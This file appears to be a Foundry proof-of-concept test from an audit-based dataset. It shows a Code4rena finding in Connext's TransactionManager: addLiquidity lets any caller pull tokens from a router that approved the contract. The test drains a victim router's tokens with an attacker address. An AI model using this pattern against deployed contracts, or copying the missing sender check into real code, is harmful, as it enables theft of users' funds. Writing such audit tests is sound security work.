// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2021-07-connext__H1
// Bug: TransactionManager.addLiquidity pulls ERC20 tokens from `router` instead of `msg.sender` with no `router == msg.sender` check.
// Test: Victim router approves TransactionManager; an unauthorized attacker calls addLiquidity on victim's behalf and pulls victim's tokens into TransactionManager.
pragma solidity 0.8.4;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2021-07-connext/H1_TransactionManager.sol";

contract MockERC20 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "INSUFFICIENT_BALANCE");
        require(allowance[from][msg.sender] >= amount, "INSUFFICIENT_ALLOWANCE");
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract TransactionManager_poc is Test {
    TransactionManager tm;
    MockERC20 token;
    address victimRouter = address(0x1111);
    address attacker = address(0xBAD);

    function setUp() public {
        tm = new TransactionManager(1);
        token = new MockERC20();
        token.mint(victimRouter, 100e18);
        vm.prank(victimRouter);
        token.approve(address(tm), type(uint256).max);
    }

    function test_addLiquidity_pullsOtherRouterTokens() public {
        vm.prank(attacker);
        tm.addLiquidity(100e18, address(token), victimRouter);

        assertEq(token.balanceOf(victimRouter), 0);
        assertEq(token.balanceOf(address(tm)), 100e18);
        assertEq(tm.routerBalances(victimRouter, address(token)), 100e18);
    }
}
